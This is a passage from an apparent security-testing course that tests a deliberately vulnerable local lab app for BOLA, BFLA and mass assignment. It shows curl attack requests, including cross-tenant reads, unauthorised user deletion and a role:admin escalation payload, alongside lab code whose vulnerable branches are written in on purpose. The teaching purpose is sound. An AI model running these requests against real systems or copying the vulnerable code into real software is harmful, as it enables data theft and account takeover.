| Severity | **7.1 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:N/SI:N/SA:N` |
| Proposed priority | P1 – leak of confidential financial data between customers, exploitable with any account, including a trial account |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Accounts used | `tenantA_user` (alice@alpha.finpulse.test, Org Alpha, analyst), `tenantB_user` (bob@beta.finpulse.test, Org Beta, analyst), `viewer_user` (vera@alpha.finpulse.test, Org Alpha, viewer) |

**Steps to reproduce:**

1. Log in as Alice (`POST /api/v1/auth/login`) and keep the token.
2. `GET /api/v1/reports` → the list contains only `1043401`, `1043403`, `1043405` (Org Alpha): correct behaviour, used as the baseline.
3. `GET /api/v1/reports/1043402` with Alice's token → `200` with `"tenantId":"t-beta"`, `"tenantName":"Org Beta SA"`, `"classification":"confidential"`, `"totalAmount":96410.2`.
4. Repeat with `1043404` → `200`, "Payroll Org Beta – noiembrie 2026" (November 2026), `152300 EUR`.
5. Reverse control: with Bob's token, `GET /api/v1/reports/1043401` → `200`, the Org Alpha report.
6. Sub-resource: `GET /api/v1/reports/1043402/comments` with Alice's token → `200`, Org Beta's internal comment.

**Expected result:** for any report of another tenant, `404 {"error":"not_found","message":"Resource not found"}`, identical to the response for a non-existent id; the same for `/comments`.

**Actual result:** the reports and comments of any tenant are returned to any authenticated user; sweeping 8 consecutive ids reveals all reports of the platform (evidence: the transcripts `s4_02_bola_reports` and `s4_03_id_sweep`, the tests `BOLA: alice cannot read an Org Beta report (404)` and `BOLA: bob cannot read an Org Alpha report (404)` in `access-control.spec.ts`, failed in the `vulnerable` project).

**Impact:** any customer of the platform, including one freshly created on a trial plan, can read the cash-flow, payroll and internal comments of every other customer. For a financial SaaS, this is a breach of confidentiality with contractual (obligations towards customers) and legal (GDPR, Art. 32–34, for the personal data in payroll) consequences.

**Remediation recommendation:** tenant filtering **in the query** (`WHERE id = ? AND tenantId = ?`, with `tenantId` taken from the verified identity, never from the request), applied centrally (an access function or middleware used by every route that receives an id, including sub-resources); a `404` response for other tenants' objects; a regression test with two accounts from two tenants for every route with an id.

**Retest:** in `FINPULSE_MODE=secure`, steps 3–6 return `404` with a body identical to the one for `9999999`, and steps 1–2 are unchanged → **fixed (verified)**.
:::

> 💡 Did you know? The vector has `PR:L`: the attacker needs an account, but an ordinary one, of the lowest level. `VI:N` because the route only reads; had the bug also existed on `PATCH /reports/:id`, you would have `VI:H` and a higher score. `SC:N` (no impact on "subsequent" systems) because Org Beta's data lives in the **same** vulnerable system, FinPulse. Some assessors choose `SC:H` on the grounds that the foreign tenant is another "organisation". Discuss the option with the team and apply it consistently across the whole register.

::: info 🧪 Reflection exercise
FinPulse uses 7-digit sequential ids starting at `1043401`. Imagine a real platform with the same design and about one million reports, with the API answering in 50 ms. How long does it take, with a single connection, to walk through the whole range? Which **detective** control (not preventive) would have flagged the attack within the first minutes, and which data should the log contain for the alert to be possible? (Hint: Bonus B.3 and Session 8.)
:::

## Chapter 3: UUIDs, orders and the 404 vs 403 policy 🧾

::: info 🧠 Perspective
After the first BOLA report, a team's usual reaction is: "let's switch to UUIDs, nobody can guess the ids any more". It is a useful measure, but it fixes nothing. In this chapter you test FinPulse's invoices, which already use UUIDs, and the orders, where the object's **owner** comes into play, not just the tenant. Then you pin down the rule that says **which status code** each refusal gets, so that the responses do not become a source of information themselves.
:::

### 3.1 UUIDs are not access control

![Fig. 6 — Sequential id vs UUID: guessing vs leaking](/images/sessions/security-testing-owasp/sec_s4_en/fig06_id_space.png)
<span class="image-caption">**Fig. 6** — Sequential id vs UUID: guessing vs leaking:</span>

- **A sequential id** can be guessed: `+1` and `-1` give the neighbouring objects, and a loop of a few hundred requests covers the whole range.
- **A UUID v4** has 122 random bits and cannot be guessed. That only changes the **cost** of the attack, not whether it exists: UUIDs travel everywhere, in shared links and notification e-mails, in logs and in the `Referer` header, in the browser history, in exports, in search results, in support tickets, in webhooks and in generated PDFs.
- **The takeaway:** a UUID is an identifier, not a password. Access control stays the same: the server checks the tenant on every request. For QA, the test is done exactly as with sequential ids, but you need a real UUID from the other tenant, obtained **legitimately** with your own test account in that tenant.

::: info 🧪 FinPulse Lab: invoices (UUID) and orders, vulnerable vs. secure
The script `s4_04_uuid_orders.sh` requests, with Alice's token, her own invoice `3f9a6c2e-…` and Org Beta's invoice `b7e1d9a4-…`, then Org Beta's order `5002`; with Bob's token it requests Alice's order `5001`.

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  BOB=$(login bob@beta.finpulse.test 'Beta#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/invoices/3f9a6c2e-1b7d-4e8a-9c21-5d0e7f4a1b01" -H \
  "Authorization: Bearer $ALICE"
{"id":"3f9a6c2e-1b7d-4e8a-9c21-5d0e7f4a1b01","tenantId":"t-alpha","number":"INV-ALPHA-20
26-0042","customer":"Contoso Retail SRL","amount":12450,"currency":"EUR","status":"paid"
,"issuedAt":"2026-11-02"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/invoices/b7e1d9a4-6c3f-4f2b-8e5a-0a9c3d7e2f11" -H \
  "Authorization: Bearer $ALICE"
{"id":"b7e1d9a4-6c3f-4f2b-8e5a-0a9c3d7e2f11","tenantId":"t-beta","number":"INV-BETA-2026
-0107","customer":"Fabrikam Industries SA","amount":8900,"currency":"EUR","status":"open
","issuedAt":"2026-11-25"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/orders/5002" -H "Authorization: Bearer $ALICE"
{"id":5002,"tenantId":"t-beta","userId":2001,"status":"submitted","items":[{"sku":"FP-PL
AN-PRO","quantity":1,"unitPrice":199}],"total":199,"createdAt":"2026-11-15T14:00:00Z"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/orders/5001" -H "Authorization: Bearer $BOB"
{"id":5001,"tenantId":"t-alpha","userId":1001,"status":"paid","items":[{"sku":"FP-PLAN-B
ASIC","quantity":1,"unitPrice":49}],"total":49,"createdAt":"2026-11-01T09:00:00Z"}
HTTP 200
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); \
  BOB=$(login bob@beta.finpulse.test 'Beta#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/invoices/3f9a6c2e-1b7d-4e8a-9c21-5d0e7f4a1b01" -H \
  "Authorization: Bearer $ALICE"
{"id":"3f9a6c2e-1b7d-4e8a-9c21-5d0e7f4a1b01","tenantId":"t-alpha","number":"INV-ALPHA-20
26-0042","customer":"Contoso Retail SRL","amount":12450,"currency":"EUR","status":"paid"
,"issuedAt":"2026-11-02"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/invoices/b7e1d9a4-6c3f-4f2b-8e5a-0a9c3d7e2f11" -H \
  "Authorization: Bearer $ALICE"
{"error":"not_found","message":"Resource not found"}
HTTP 404

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/orders/5002" -H "Authorization: Bearer $ALICE"
{"error":"not_found","message":"Resource not found"}
HTTP 404

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/orders/5001" -H "Authorization: Bearer $BOB"
{"error":"not_found","message":"Resource not found"}
HTTP 404
```

- **The invoices:** in vulnerable mode, Org Beta's UUID (`INV-BETA-2026-0107`, customer "Fabrikam Industries SA", `8900 EUR`) is returned to Alice with `200`. The UUID protected nothing; knowing it was enough. In secure mode → `404`.
- **The orders:** the same problem on `GET /orders/:id`, in both directions. In secure mode, both requests return `404`.
- **A format detail:** the invoice handler lowercases the id (`toLowerCase()`) before the lookup, so `B7E1D9A4-…` finds the same invoice. Format variants (upper case, spaces, leading zeros on numeric ids, `1043402.0`, `+1043402`) are separate test cases: sometimes the access check and the lookup normalise differently and one variant "slips through" the check. The upper-case test is part of the mission in 9.16.
:::

### 3.2 The object's owner: same tenant does not mean access

The tenant is the first filter, but not the only one. Order `5001` belongs to Org Alpha **and** to user `1001` (Alice). FinPulse's policy says an order is read by its owner and the tenant's admin, not by any colleague. This is where the second refusal code, `403`, appears.

### 3.3 The response policy: 401, 400, 404, 403

![Fig. 7 — FinPulse response policy: 401 · 400 · 404 · 403 · 200](/images/sessions/security-testing-owasp/sec_s4_en/fig07_response_policy.png)
<span class="image-caption">**Fig. 7** — FinPulse response policy: 401 · 400 · 404 · 403 · 200:</span>

- **401 Unauthorized:** the token is missing, invalid or revoked. It is the only code that says "I don't know who you are".
- **400 Bad Request:** the id does not have the expected format (`abc`, `-1`, 20 digits). The response is generic (`Invalid report id`), without a stack trace (Session 2).
- **404 Not Found:** the object does not exist **in your tenant**. For the caller, "belongs to another customer" and "does not exist" are the same situation and get the same response, byte for byte.
- **403 Forbidden:** the object is in your tenant, but your role does not allow the action (viewer on a `confidential` report, viewer on a colleague's order, analyst on `/admin/*`).
- **The order of the checks matters:** the tenant is checked **before** the role. If the server checked the role first, a viewer would get `403` for a confidential Org Beta report and `404` for a non-existent id, and the difference would confirm that the report exists.

> 💡 Did you know? The HTTP specification (RFC 9110, section 15.5.4, on `403`) explicitly allows this behaviour: a server that does not want to reveal that a resource exists but is forbidden may answer `404` instead of `403`. GitHub does exactly that for private repositories: a user without access gets `404`, not `403`. For QA, the golden rule is not "404 or 403" but a **documented policy applied consistently**. FinPulse documents it in `LAB_SPEC` §2.

::: info 🧪 FinPulse Lab: the 404 vs 403 policy, vulnerable vs. secure
The script `s4_05_404_vs_403.sh` compares, for Bob, Org Alpha's existing report with a non-existent id (status **and** body size), then tests Vera on the confidential report `1043405` and on Alice's order, the admin on the same order, and a malformed id.

```console
qa@finpulse-lab:~$ BOB=$(login bob@beta.finpulse.test 'Beta#2026'); VERA=$(login \
  vera@alpha.finpulse.test 'Viewer#2026'); ADMIN=$(login admin@alpha.finpulse.test \
  'Admin#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code} · %{size_download} B\n" \
  "http://localhost:3000/api/v1/reports/1043401" -H "Authorization: Bearer $BOB"
{"id":1043401,"tenantId":"t-alpha","ownerId":1001,"title":"Cash-flow Q3 2026 – Org Alpha
","classification":"internal","period":"2026-Q3","totalAmount":184250.75,"currency":"EUR
","createdAt":"2026-10-05T09:12:00Z","tenantName":"Org Alpha SRL"}
HTTP 200 · 244 B

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code} · %{size_download} B\n" \
  "http://localhost:3000/api/v1/reports/9999999" -H "Authorization: Bearer $BOB"
{"error":"not_found","message":"Resource not found"}
HTTP 404 · 52 B

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/1043405" -H "Authorization: Bearer $VERA"
{"id":1043405,"tenantId":"t-alpha","ownerId":1002,"title":"Board pack Org Alpha – confid
ențial","classification":"confidential","period":"2026-Q4","totalAmount":0,"currency":"E
UR","createdAt":"2026-12-02T10:00:00Z","tenantName":"Org Alpha SRL"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/orders/5001" -H "Authorization: Bearer $VERA"
{"id":5001,"tenantId":"t-alpha","userId":1001,"status":"paid","items":[{"sku":"FP-PLAN-B
ASIC","quantity":1,"unitPrice":49}],"total":49,"createdAt":"2026-11-01T09:00:00Z"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/orders/5001" -H "Authorization: Bearer $ADMIN" | \
  cut -c1-90
{"id":5001,"tenantId":"t-alpha","userId":1001,"status":"paid","items":[{"sku":"FP-PLAN-B
AS
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/reports/abc" -H "Authorization: Bearer $BOB" | cut \
  -c1-110
{"error":"internal_error","message":"invalid input syntax for type integer: \"abc\"","st
ack":"Error: invalid i
HTTP 500
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ BOB=$(login bob@beta.finpulse.test 'Beta#2026'); VERA=$(login \
  vera@alpha.finpulse.test 'Viewer#2026'); ADMIN=$(login admin@alpha.finpulse.test \
  'Admin#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code} · %{size_download} B\n" \
  "http://localhost:3001/api/v1/reports/1043401" -H "Authorization: Bearer $BOB"
{"error":"not_found","message":"Resource not found"}
HTTP 404 · 52 B

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code} · %{size_download} B\n" \
  "http://localhost:3001/api/v1/reports/9999999" -H "Authorization: Bearer $BOB"
{"error":"not_found","message":"Resource not found"}
HTTP 404 · 52 B

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/1043405" -H "Authorization: Bearer $VERA"
{"error":"forbidden","message":"Insufficient permissions"}
HTTP 403

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/orders/5001" -H "Authorization: Bearer $VERA"
{"error":"forbidden","message":"Insufficient permissions"}
HTTP 403

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/orders/5001" -H "Authorization: Bearer $ADMIN" | \
  cut -c1-90
{"id":5001,"tenantId":"t-alpha","userId":1001,"status":"paid","items":[{"sku":"FP-PLAN-B
AS
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/reports/abc" -H "Authorization: Bearer $BOB" | cut \
  -c1-110
{"error":"bad_request","message":"Invalid report id"}
HTTP 400
```

- **The key comparison:** in secure mode, "Org Alpha's report" and "the non-existent report" both return `HTTP 404 · 52 B`, with the same body. In vulnerable mode, the first returns `200 · 244 B`: the size difference alone would have been enough for enumeration, even if the server had not returned the data.
- **Vera and the confidential report:** vulnerable → `200` with "Board pack Org Alpha – confidențial" [confidential]; secure → `403 {"error":"forbidden","message":"Insufficient permissions"}`. Here `403` is correct: Vera is in the same tenant, so the lab's policy confirms that the report exists, not its content. In vulnerable mode she even sees it in the list (FP-SEC-408); in secure mode, after the lab v3 fix, the list no longer shows it to her.
- **Alice's order:** Vera → `403` in secure mode (she is neither the owner nor an admin); the admin → `200` in both modes.
- **The malformed id `abc`:** vulnerable → `500` with the database message and the stack trace (`"stack":"Error: invalid i…`, cut here at 110 characters); secure → `400 {"error":"bad_request","message":"Invalid report id"}`. It is the same defect as in Session 2, now seen from the authorisation angle: a `500` on a foreign id is an oracle too.
:::

::: warning 🕵️ Tester's Eye: Compare three things, not one
For every "foreign object" / "non-existent object" pair, compare the **status**, the **body** (including its length and headers such as `Content-Length` and `ETag`) and the **response time** (the median of 10–20 requests, as with user enumeration in Session 3). A server that answers `404` in both cases but takes 30 ms longer for objects that exist (because it loads the object first and checks the tenant afterwards) still reveals their existence. In Postman, save both responses as examples and compare them; in Playwright, compare `await res.body()` byte for byte.
:::

## Chapter 4: BFLA – admin functions called directly 🛂

::: info 🧠 Perspective
In Session 1 you found the routes `/api/v1/admin/users`, `/admin/export` and `DELETE /admin/users/:id` in FinPulse's JavaScript bundle, even though the administration menu did not appear for Vera. In Session 2, the GraphQL introspection showed the `AdminExport` type. At the time you noted: "hidden in the UI, to be checked on the API". BFLA (*Broken Function Level Authorization*) is exactly that check: a function reserved for a high role is protected only by the fact that the UI does not show it.
:::

### 4.1 Where a function "hides" and where it is really checked

![Fig. 8 — BFLA: where an admin function "hides" and where it is really checked](/images/sessions/security-testing-owasp/sec_s4_en/fig08_bfla_layers.png)
<span class="image-caption">**Fig. 8** — BFLA: where an admin function "hides" and where it is really checked:</span>

- **The UI menu** and **the SPA router** are cosmetic: they run in the user's browser, which can bypass them with DevTools, Postman or curl. Useful for the user experience, with no security value.
- **The role middleware** (`requireRole('admin')` or the gateway equivalent) is the first real control: for viewer and analyst it answers `403` before the handler runs.
- **The handler** applies the second real control: even for an admin, it filters the data by the admin's tenant.
- **The audit log** does not prevent anything, but makes detection and investigation possible (who exported what, when, from which IP), a topic of Session 8.
- **The takeaway:** a BFLA test is always done **through the API**, with the low role's token. "We hid the button" is not a fix. It is exactly challenge 9.2 (`sec-s4-3`).

In FinPulse, the difference between the modes is a single function in `lab/src/auth.js`:

```javascript
// Role check that is enforced ONLY in secure mode (vulnerable = BFLA: "hidden in the UI" only).
function requireRoleSecure(minRole) {
  return (req, res, next) => {
    if (!SECURE || hasRole(req.user, minRole)) return next();
    return forbidden(res);
  };
}
// lab/src/routes/api.js
router.get('/admin/users', requireAuth, requireRoleSecure('admin'), (req, res) => { /* … */ });
```

::: info 🧪 FinPulse Lab: BFLA on /admin/*, vulnerable vs. secure
The script `s4_06_bfla.sh` requests the user list without a token and with Vera's token, exports the CSV with Alice's token, tries to delete a user as Alice (analyst), then, as the Org Alpha admin, a user from Org Beta and the admin themself.

```console
qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); ADMIN=$(login \
  admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users"
{"error":"unauthorized","message":"Authentication required"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $VERA"
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"t-alpha","displayName":"Andrei Ionescu (Admin)"},{"id":1003,"ema
il":"vera@alpha.finpulse.test","role":"viewer","tenantId":"t-alpha","displayName":"Vera 
Stan"},{"id":2001,"email":"bob@beta.finpulse.test","role":"analyst","tenantId":"t-beta",
"displayName":"Bob Marinescu"}],"total":4}
HTTP 200

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3000/api/v1/admin/export" -H \
  "Authorization: Bearer $ALICE" | grep -E \
  '^(HTTP|Content-Type|Content-Disposition)|^id,|@|^\{'
HTTP/1.1 200 OK
Content-Disposition: attachment; filename="users-export.csv"
Content-Type: text/csv; charset=utf-8
id,email,role,tenantId,displayName
1001,alice@alpha.finpulse.test,analyst,t-alpha,"Alice Popescu"
1002,admin@alpha.finpulse.test,admin,t-alpha,"Andrei Ionescu (Admin)"
1003,vera@alpha.finpulse.test,viewer,t-alpha,"Vera Stan"
2001,bob@beta.finpulse.test,analyst,t-beta,"Bob Marinescu"

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X DELETE \
  "http://localhost:3000/api/v1/admin/users/1003" -H \
  "Authorization: Bearer $ALICE"
{"deleted":1003}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X DELETE \
  "http://localhost:3000/api/v1/admin/users/2001" -H \
  "Authorization: Bearer $ADMIN"
{"deleted":2001}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X DELETE \
  "http://localhost:3000/api/v1/admin/users/1002" -H \
  "Authorization: Bearer $ADMIN"
{"deleted":1002}
HTTP 200
```

The same requests against the secure mode:

```console
qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026'); ADMIN=$(login \
  admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users"
{"error":"unauthorized","message":"Authentication required"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $VERA"
{"error":"forbidden","message":"Insufficient permissions"}
HTTP 403

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3001/api/v1/admin/export" -H \
  "Authorization: Bearer $ALICE" | grep -E \
  '^(HTTP|Content-Type|Content-Disposition)|^id,|@|^\{'
HTTP/1.1 403 Forbidden
Content-Type: application/json; charset=utf-8
{"error":"forbidden","message":"Insufficient permissions"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X DELETE \
  "http://localhost:3001/api/v1/admin/users/1003" -H \
  "Authorization: Bearer $ALICE"
{"error":"forbidden","message":"Insufficient permissions"}
HTTP 403

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X DELETE \
  "http://localhost:3001/api/v1/admin/users/2001" -H \
  "Authorization: Bearer $ADMIN"
{"error":"not_found","message":"Resource not found"}
HTTP 404

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X DELETE \
  "http://localhost:3001/api/v1/admin/users/1002" -H \
  "Authorization: Bearer $ADMIN"
{"error":"bad_request","message":"Admins cannot delete their own account"}
HTTP 400
```

- **No token:** `401` in both modes. Authentication works; the problem comes after it.
- **Vera (viewer) on `GET /admin/users`:** vulnerable → `200` with **all** users of the platform, from both tenants (e-mails, roles, names). Secure → `403`.
- **Alice (analyst) on `POST /admin/export`:** vulnerable → `200`, `Content-Disposition: attachment; filename="users-export.csv"`, and the CSV also contains the row `2001,bob@beta.finpulse.test,…`. Secure → `403`, with no data row.
- **Alice on `DELETE /admin/users/1003`:** vulnerable → `200 {"deleted":1003}`; an analyst deleted Vera's account. Secure → `403`.
- **The Org Alpha admin on `DELETE /admin/users/2001` (Org Beta):** vulnerable → `200`; secure → `404`. The role is right, but the object belongs to another tenant: a fixed BFLA does not automatically mean a fixed BOLA. It is **FP-SEC-407** in the register.
- **The admin on themself (`1002`):** vulnerable → `200`, the admin deleted their own account (and, because of FP-SEC-301 from Session 3, their token stays valid as a "ghost"); secure → `400 Admins cannot delete their own account`. It is a business rule rather than a security rule in the strict sense, but it prevents a tenant from being left without any administrator.
:::

![Photo 4 — An "All Access" pass from the 2006 Warped Tour](/images/sessions/security-testing-owasp/photos/sec_s4_pass.jpg)
<span class="image-caption">**Photo 4** — An "All Access" backstage pass from the 2006 Warped Tour. At a concert, the role is printed on the pass: "All Access", "Crew", "Guest". The pass is worth nothing if nobody stands at the backstage door to read it. BFLA is a "Staff only" door without a guard: your "Guest" pass gets through because nobody checks. Source: Wehwalt (English Wikipedia), Wikimedia Commons, licence public domain (https://commons.wikimedia.org/wiki/File:Warpedtourpass.jpg).</span>

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-402 – BFLA: the administration functions (`GET /admin/users`, `POST /admin/export`, `DELETE /admin/users/:id`) can be called by any role, for all tenants**

| Field | Value |
|---|---|
| Classification | OWASP A01:2021 / A01:2025 Broken Access Control · API5:2023 Broken Function Level Authorization · CWE-862 Missing Authorization · CWE-285 Improper Authorization · WSTG-ATHZ-02, WSTG-ATHZ-03 · ASVS 5.0 V8 (8.2, 8.3) |
| Severity | **8.7 High** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Proposed priority | P0 – a viewer account reads, exports and deletes the users of any tenant |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Accounts used | `viewer_user` (vera@alpha.finpulse.test, viewer), `tenantA_user` (alice@alpha.finpulse.test, analyst) |

**Steps to reproduce:**

1. Log in as Vera; in the UI, the "Administration" menu is not shown (correct UI behaviour).
2. `GET /api/v1/admin/users` with Vera's token → `200`, `"total":4`, including `bob@beta.finpulse.test` from Org Beta.
3. `POST /api/v1/admin/export` with Alice's token → `200 text/csv`, `Content-Disposition: attachment; filename="users-export.csv"`, 4 data rows from both tenants.
4. `DELETE /api/v1/admin/users/1003` with Alice's token → `200 {"deleted":1003}`; Vera's account no longer exists (`POST /__lab/reset` restores the data).

**Expected result:** `403 {"error":"forbidden","message":"Insufficient permissions"}` for any role other than `admin`, on all three routes; for the admin, data from their own tenant only.

**Actual result:** the administration routes are protected only by the UI; any authenticated role calls them directly, with effect on all tenants (evidence: the transcript `s4_06_bfla`, the tests `BFLA: viewer cannot list users (403)`, `BFLA: analyst cannot delete users (403)`, `BFLA: analyst cannot export all users (403)` in `access-control.spec.ts` and the cells `AZ-06`…`AZ-09` of the automated matrix).

**Impact:** confidentiality (the full list of every customer's users, useful for phishing and for the attacks from Session 3), integrity and availability (deleting any account, including other tenants' administrators, i.e. locking out an entire customer).

**Remediation recommendation:** role middleware applied to the whole `/api/v1/admin/*` prefix (deny by default: a new route under `/admin` is protected automatically), filtering by the admin's tenant in the handler, a ban on self-deletion, an audit log for export and deletion; the regression tests in `access-control.spec.ts` and `authz-matrix.spec.ts` run on every pull request.

**Retest:** in `FINPULSE_MODE=secure`, steps 2–4 return `403`; the admin gets only Org Alpha's users and `404` for `DELETE /admin/users/2001` → **fixed (verified)**.
:::

> 💡 Did you know? `VA:H` (availability) appears because deleting a user locks them out completely; had the routes been read-only, the vector would have been the one of FP-SEC-401 (7.1). Some teams split the BFLA into three reports, one per route. The QualiAdept recommendation: **one report per root cause** (the missing role middleware on `/admin/*`), with all affected routes as steps, plus a separate report for FP-SEC-407 (admin without a tenant limit), because it has another cause and another fix.

### 4.2 How you find "hidden" functions

For BFLA, the hard part is not the test but the **inventory**: you need to know which functions exist. Sources, in order of efficiency: the OpenAPI specification (`/openapi.json`, `/swagger`, `/api-docs`); the application's JavaScript bundle (search for `"/api/v1/admin"` in the Sources tab of DevTools); GraphQL introspection (Session 2); the team's Postman collections; the Network tab while you use the application as an **admin** (export a HAR cleaned of tokens and replay the requests with the viewer's token); naming conventions (`/admin`, `/internal`, `/manage`, `/v1/…` vs `/v2/…`); and alternative methods on the same route (`GET /users/1003` allowed, but `DELETE /users/1003` not checked).

::: warning 🕵️ Tester's Eye: Change the method, not only the role
For every administrative route, try all relevant methods (`GET`, `POST`, `PUT`, `PATCH`, `DELETE`), even if the UI uses only one. A frequent bug: `GET /api/v1/users/:id` is protected, while `PUT` and `DELETE` on the same path are routed to an old handler without the check. Also check old API versions (`/api/v0/admin/users`) the team forgot to switch off, and path variants the framework treats the same way (`/api/v1/admin/users/`, `/api/v1//admin/users`, `/API/v1/admin/users`). For each one write down: status, body, and whether the action had an effect (re-read the state after a `DELETE` that apparently answered with an error).
:::

## Chapter 5: Mass assignment on `PATCH /api/v1/profile` 🧬

::: info 🧠 Perspective
In the Manual Testing course you tested the profile form: mandatory fields, maximum lengths, special characters. The form has only two fields, `displayName` and `phone`. The server, however, receives a JSON object, and JSON can contain anything. Mass assignment happens when the server copies **all** fields from the request straight into the data model, including those the form never sent: `role`, `tenantId`, `isVerified`, `creditLimit`.
:::

### 5.1 From one extra field to a new admin

![Fig. 9 — Mass assignment: from one extra field to a new admin](/images/sessions/security-testing-owasp/sec_s4_en/fig09_mass_assignment.png)
<span class="image-caption">**Fig. 9** — Mass assignment: from one extra field to a new admin:</span>

- **The request** sends `displayName` (legitimate) plus `role` and `creditLimit` (added by the tester in Postman or curl).
- **The vulnerable mode** does `Object.assign(u, patch)`: every key in the body overwrites the field with the same name in the user record.
- **The effect** is not always visible immediately. In FinPulse, the current token still has `"role":"analyst"`; at the **next login**, the new token contains `"role":"admin"`, and the escalation becomes effective.
- **The secure mode** uses an **allowlist** (DTO): it accepts only `displayName` and `phone`, validates them and rejects any other key with `400 Field not allowed: <field>`, saving nothing.

The code of both variants, from `lab/src/routes/api.js`:

```javascript
router.patch('/profile', requireAuth, (req, res) => {
  const u = store.findUser(req.user.id);
  const patch = body(req);
  if (!SECURE) {
    Object.assign(u, patch); // VULNERABLE: mass assignment – role, tenantId, isVerified, creditLimit… all accepted
    return res.json(profileView(u));
  }
  const ALLOWED = ['displayName', 'phone'];
  for (const key of Object.keys(patch)) {
    if (!ALLOWED.includes(key)) return badRequest(res, `Field not allowed: ${key}`);
  }
  // … validation: displayName 1-80 chars, phone ^[0-9 +()-]{3,30}$
  Object.assign(u, _.pick(patch, ALLOWED));
  return res.json(profileView(u));
});
```

### 5.2 Lab: four steps, two escalations

The test follows the order of challenge 9.11 (`sec-s4-7`): **baseline → attack → re-read → impact**.

::: info 🧪 FinPulse Lab: mass assignment, vulnerable vs. secure
The script `s4_07_mass_assignment.sh` reads Alice's profile, sends a `PATCH` with `role` and `creditLimit`, re-reads the profile, logs in again and decodes the `tid` and `role` claims of the new token locally, then sends a `PATCH` with `tenantId` and, after one more login, requests the report list.

```console
qa@finpulse-lab:~$ ALICE=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $ALICE"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X PATCH \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $ALICE" -H \
  'Content-Type: application/json' -d \
  '{"displayName":"Alice QA","role":"admin","creditLimit":999999}'
